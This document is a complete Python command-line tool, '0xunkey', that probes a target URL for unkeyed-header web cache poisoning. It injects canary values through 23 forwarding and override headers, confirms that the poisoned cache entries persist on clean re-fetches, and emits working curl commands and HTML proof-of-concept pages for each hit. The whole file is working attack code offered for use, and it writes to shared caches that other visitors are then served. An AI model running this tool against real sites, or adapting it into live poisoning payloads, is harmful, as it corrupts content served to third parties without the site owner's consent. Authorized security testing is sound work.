#!/usr/bin/env python3
"""0xunkey - unkeyed-header cache poisoning probe and PoC builder."""

import argparse
import html
import os
import random
import string
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import urlparse

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning

VERSION = "0.1.0"
USER_AGENT = f"0xunkey/{VERSION}"

PROBES = [
    ("X-Forwarded-Host", "host"),
    ("X-Host", "host"),
    ("X-Forwarded-Server", "host"),
    ("X-HTTP-Host-Override", "host"),
    ("X-Forwarded-Hostname", "host"),
    ("Forwarded", "fwd"),
    ("X-Original-URL", "path"),
    ("X-Rewrite-URL", "path"),
    ("X-Forwarded-Prefix", "path"),
    ("X-Forwarded-Path", "path"),
    ("X-Forwarded-URI", "path"),
    ("X-Forwarded-Scheme", "scheme"),
    ("X-Forwarded-Proto", "scheme"),
    ("X-Forwarded-Ssl", "scheme"),
    ("X-Forwarded-For", "ip"),
    ("X-Real-IP", "ip"),
    ("X-Client-IP", "ip"),
    ("X-Remote-IP", "ip"),
    ("True-Client-IP", "ip"),
    ("CF-Connecting-IP", "ip"),
    ("X-Originating-IP", "ip"),
    ("X-Cluster-Client-IP", "ip"),
    ("X-Custom-IP-Authorization", "ip"),
]


@dataclass
class ProbeResult:
    header: str
    kind: str
    marker: str
    sent_value: str
    probe_url: str
    reflected_in: list = field(default_factory=list)
    persisted: bool = False
    body_excerpt: str = ""
    error: str = ""


# -- color setup ------------------------------------------------------------

RESET = GREEN = YELLOW = DIM = BOLD = RED = CYAN = ""


def setup_color(force_off):
    global RESET, GREEN, YELLOW, DIM, BOLD, RED, CYAN
    if force_off or os.environ.get("NO_COLOR") or not sys.stdout.isatty():
        return
    RESET = "\x1b[0m"
    GREEN = "\x1b[32m"
    YELLOW = "\x1b[33m"
    DIM = "\x1b[2m"
    BOLD = "\x1b[1m"
    RED = "\x1b[31m"
    CYAN = "\x1b[36m"


# -- probe construction -----------------------------------------------------

def random_tag(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def synthesize_value(kind, header, tag):
    """Return (header_value_to_send, searchable_marker_substring)."""
    if kind == "host":
        host = f"unkeycanary{tag}.example.invalid"
        return host, host
    if kind == "fwd":
        host = f"unkeycanary{tag}.example.invalid"
        return f"host={host}", host
    if kind == "path":
        return f"/unkeycanary{tag}/", f"unkeycanary{tag}"
    if kind == "scheme":
        return f"https-unkeycanary{tag}", f"unkeycanary{tag}"
    if kind == "ip":
        octet = sum(ord(c) for c in tag) % 200 + 50
        ip = f"203.0.113.{octet}"
        return ip, ip
    raise ValueError(f"unknown probe kind: {kind}")


def probe_url_for(base, tag):
    sep = "&" if urlparse(base).query else "?"
    return f"{base}{sep}_cb={tag}"


# -- reflection detection ---------------------------------------------------

def find_reflections(response, marker):
    locations = []
    body = response.text or ""
    if marker.lower() in body.lower():
        locations.append("body")
    for name, value in response.headers.items():
        if value and marker.lower() in value.lower():
            locations.append(f"the {name} header")
    return locations


def excerpt_around(text, marker, span=120):
    if not text:
        return ""
    idx = text.lower().find(marker.lower())
    if idx < 0:
        return ""
    start = max(0, idx - span // 2)
    end = min(len(text), idx + len(marker) + span // 2)
    snippet = text[start:end]
    return " ".join(snippet.split())


# -- single probe -----------------------------------------------------------

def run_probe(session, base_url, header, kind, extra_headers, timeout, verify):
    tag = random_tag()
    sent_value, marker = synthesize_value(kind, header, tag)
    p_url = probe_url_for(base_url, tag)

    poisoned_headers = dict(extra_headers or {})
    poisoned_headers[header] = sent_value

    try:
        marker_resp = session.get(
            p_url,
            headers=poisoned_headers,
            timeout=timeout,
            verify=verify,
            allow_redirects=False,
        )
    except requests.RequestException as exc:
        return ProbeResult(header, kind, marker, sent_value, p_url, error=str(exc))

    locs = find_reflections(marker_resp, marker)
    if not locs:
        return ProbeResult(header, kind, marker, sent_value, p_url)

    excerpt = excerpt_around(marker_resp.text, marker)

    try:
        clean_resp = session.get(
            p_url,
            headers=dict(extra_headers or {}),
            timeout=timeout,
            verify=verify,
            allow_redirects=False,
        )
    except requests.RequestException as exc:
        return ProbeResult(
            header, kind, marker, sent_value, p_url,
            reflected_in=locs, body_excerpt=excerpt, error=str(exc),
        )

    persisted = bool(find_reflections(clean_resp, marker))
    return ProbeResult(
        header=header,
        kind=kind,
        marker=marker,
        sent_value=sent_value,
        probe_url=p_url,
        reflected_in=locs,
        persisted=persisted,
        body_excerpt=excerpt,
    )


# -- emit helpers -----------------------------------------------------------

def shell_quote(s):
    if not s or any(c in s for c in " \t\"'$`\\!*?[]{}()<>|&;"):
        return "'" + s.replace("'", "'\\''") + "'"
    return s


def build_curl(url, sent_headers, extra_headers):
    parts = ["curl", "-i", shell_quote(url)]
    for name, value in (extra_headers or {}).items():
        parts += ["-H", shell_quote(f"{name}: {value}")]
    for name, value in sent_headers.items():
        parts += ["-H", shell_quote(f"{name}: {value}")]
    return " ".join(parts)


def write_poc_html(out_dir, result, base_url, extra_headers):
    out_dir.mkdir(parents=True, exist_ok=True)
    safe_name = result.header.lower().replace("/", "_")
    path = out_dir / f"poc-{safe_name}.html"
    extra_lines = "".join(
        f"        '{html.escape(k)}': '{html.escape(v)}',\n"
        for k, v in (extra_headers or {}).items()
    )
    poc = f"""<!doctype html>
<meta charset="utf-8">
<title>0xunkey PoC - {html.escape(result.header)}</title>
<h1>cache poisoning proof of concept</h1>
<p>The cache entry at the URL below has been poisoned with header
<code>{html.escape(result.header)}: {html.escape(result.sent_value)}</code>
and persists across clean fetches. Open the URL in any browser to receive the
poisoned response.</p>
<pre id="target">{html.escape(result.probe_url)}</pre>
<button onclick="trigger()">fetch poisoned response</button>
<pre id="out"></pre>
<script>
async function trigger() {{
  const headers = {{
{extra_lines}  }};
  const r = await fetch({repr(result.probe_url)}, {{ headers, credentials: 'omit' }});
  const t = await r.text();
  document.getElementById('out').textContent = t.slice(0, 4000);
}}
</script>
"""
    path.write_text(poc, encoding="utf-8")
    return path


# -- narrative output -------------------------------------------------------

def humanize(locations):
    if not locations:
        return "nowhere"
    if len(locations) == 1:
        return f"the response {locations[0]}"
    if len(locations) == 2:
        return f"the response {locations[0]} and {locations[1]}"
    return "the response " + ", ".join(locations[:-1]) + f", and {locations[-1]}"


def describe_value(result):
    if result.kind == "host":
        return f"hostname {BOLD}{result.sent_value}{RESET}"
    if result.kind == "fwd":
        return f"Forwarded directive {BOLD}{result.sent_value}{RESET}"
    if result.kind == "path":
        return f"path {BOLD}{result.sent_value}{RESET}"
    if result.kind == "scheme":
        return f"scheme token {BOLD}{result.sent_value}{RESET}"
    return f"address {BOLD}{result.sent_value}{RESET}"


def narrate(result, extra_headers, emit, out_dir):
    if result.error and not result.reflected_in:
        print(f"{RED}{result.header}{RESET}  request error: {result.error}\n")
        return

    if not result.reflected_in:
        print(f"{DIM}{result.header}  no reflection.{RESET}")
        return

    head = f"{BOLD}{result.header}{RESET}"
    value_str = describe_value(result)
    locs = humanize(result.reflected_in)

    if result.error:
        verdict_color = YELLOW
        verdict = "Reflection observed but the persistence check failed mid-flight"
        kind_blurb = f"the follow-up clean fetch errored out ({result.error})"
    elif result.persisted:
        verdict_color = GREEN
        verdict = "Persistent cache poisoning confirmed"
        kind_blurb = f"the cache key did not include {result.header}, so a clean fetch served the poisoned body"
    else:
        verdict_color = YELLOW
        verdict = "Reflection observed but key-bound"
        kind_blurb = f"the cache key included {result.header}, so the poisoning did not stick"

    print(head)
    print(
        f"  Sent the marker {value_str} and the response echoed it in {locs}. "
        f"On a follow-up fetch with no probe header, {kind_blurb}. "
        f"{verdict_color}{verdict}.{RESET}"
    )

    if result.body_excerpt:
        snippet = result.body_excerpt
        if len(snippet) > 140:
            snippet = snippet[:137] + "..."
        print(f"  {DIM}context  {snippet}{RESET}")

    curl_line = build_curl(result.probe_url, {result.header: result.sent_value}, extra_headers)
    print(f"  {CYAN}emit     {curl_line}{RESET}")

    if result.persisted:
        verify_line = build_curl(result.probe_url, {}, extra_headers)
        print(f"  {CYAN}verify   {verify_line}{RESET}")

        if emit in ("html", "both") and "body" in result.reflected_in:
            path = write_poc_html(out_dir, result, result.probe_url, extra_headers)
            print(f"  {CYAN}poc      {path}{RESET}")

    print()


# -- preflight + summary ----------------------------------------------------

def preflight(session, base_url, extra_headers, timeout, verify):
    try:
        r = session.get(
            base_url,
            headers=dict(extra_headers or {}),
            timeout=timeout,
            verify=verify,
            allow_redirects=False,
        )
    except requests.RequestException as exc:
        return False, str(exc), None
    return True, "", r


def summary_line(results):
    persistent = sum(1 for r in results if r.persisted)
    keybound = sum(1 for r in results if r.reflected_in and not r.persisted and not r.error)
    nothing = sum(1 for r in results if not r.reflected_in and not r.error)
    errors = sum(1 for r in results if r.error and not r.reflected_in)
    return (
        f"{len(results)} probes done  -  "
        f"{GREEN}{persistent} persistent{RESET}  "
        f"{YELLOW}{keybound} key-bound{RESET}  "
        f"{DIM}{nothing} no reflection{RESET}  "
        f"{RED if errors else DIM}{errors} errors{RESET}"
    )


# -- argparse + main --------------------------------------------------------

def parse_extra_header(s):
    if ":" not in s:
        raise argparse.ArgumentTypeError(f"--header value '{s}' must be 'Name: Value'")
    name, _, value = s.partition(":")
    return name.strip(), value.strip()


def make_parser():
    p = argparse.ArgumentParser(
        prog="0xunkey",
        description="Probe a URL for unkeyed-header cache poisoning, "
                    "verify persistence with a clean re-fetch, and emit a working "
                    "curl (or poc.html) per confirmed finding.",
    )
    p.add_argument("--url", required=False, help="target URL (e.g. https://example.com/path)")
    p.add_argument("--header", action="append", type=parse_extra_header, default=[],
                   help="extra header sent on every probe and verify request, repeatable, format 'Name: Value'")
    p.add_argument("--cookies", default="",
                   help="raw Cookie header to send on every request")
    p.add_argument("--timeout", type=float, default=10.0, help="per-request timeout seconds (default 10)")
    p.add_argument("--threads", type=int, default=4, help="parallel probes (default 4)")
    p.add_argument("--insecure", action="store_true", help="skip TLS verification")
    p.add_argument("--emit", choices=["curl", "html", "both"], default="curl",
                   help="emit format for confirmed findings (default curl)")
    p.add_argument("--out", default="./0xunkey-out", help="output directory for poc.html files")
    p.add_argument("--no-color", action="store_true", help="disable ANSI colors")
    p.add_argument("--version", action="version", version=f"0xunkey {VERSION}")
    return p


def main(argv=None):
    parser = make_parser()
    args = parser.parse_args(argv)

    if not args.url:
        print("error: target url required (use --url)", file=sys.stderr)
        return 1

    parsed = urlparse(args.url)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        print(f"error: --url must be http(s):// with a host, got {args.url!r}", file=sys.stderr)
        return 1

    setup_color(args.no_color)

    extra_headers = dict(args.header)
    if args.cookies:
        extra_headers.setdefault("Cookie", args.cookies)

    out_dir = Path(args.out)

    session = requests.Session()
    session.headers["User-Agent"] = USER_AGENT
    adapter = HTTPAdapter(pool_connections=args.threads, pool_maxsize=args.threads)
    session.mount("http://", adapter)
    session.mount("https://", adapter)

    verify = not args.insecure
    if args.insecure:
        requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

    print(f"{BOLD}0xunkey{RESET} probing {args.url}")
    print(f"{DIM}  {len(PROBES)} unkeyed-header variants - {args.threads} workers - {args.timeout}s timeout{RESET}")
    print()

    ok, err, baseline = preflight(session, args.url, extra_headers, args.timeout, verify)
    if not ok:
        print(f"{RED}preflight failed: {err}{RESET}", file=sys.stderr)
        return 2

    cache_hint = baseline.headers.get("X-Cache") or baseline.headers.get("CF-Cache-Status") or baseline.headers.get("Age")
    cc = baseline.headers.get("Cache-Control", "")
    if cache_hint or cc:
        bits = []
        if cache_hint:
            bits.append(f"cache hint {cache_hint}")
        if cc:
            bits.append(f"Cache-Control {cc}")
        print(f"{DIM}  baseline {baseline.status_code} - {' - '.join(bits)}{RESET}")
        print()

    started = time.time()
    results = []
    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = {
            pool.submit(run_probe, session, args.url, header, kind, extra_headers, args.timeout, verify): header
            for header, kind in PROBES
        }
        for fut in as_completed(futures):
            results.append(fut.result())

    order = {h: i for i, (h, _) in enumerate(PROBES)}
    results.sort(key=lambda r: order.get(r.header, 999))

    interesting = [r for r in results if r.reflected_in or r.error]
    boring = [r for r in results if not r.reflected_in and not r.error]

    for r in interesting:
        narrate(r, extra_headers, args.emit, out_dir)

    if boring and len(boring) < len(results):
        names = ", ".join(b.header for b in boring)
        print(f"{DIM}quiet  {len(boring)} probes returned no reflection: {names}{RESET}")
        print()
    elif boring and len(boring) == len(results):
        print(f"{DIM}no reflections across the {len(results)} probes - target either rewrites or strips these headers{RESET}")
        print()

    elapsed = time.time() - started
    print(summary_line(results))
    print(f"{DIM}elapsed {elapsed:.1f}s{RESET}")

    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        sys.exit(2)
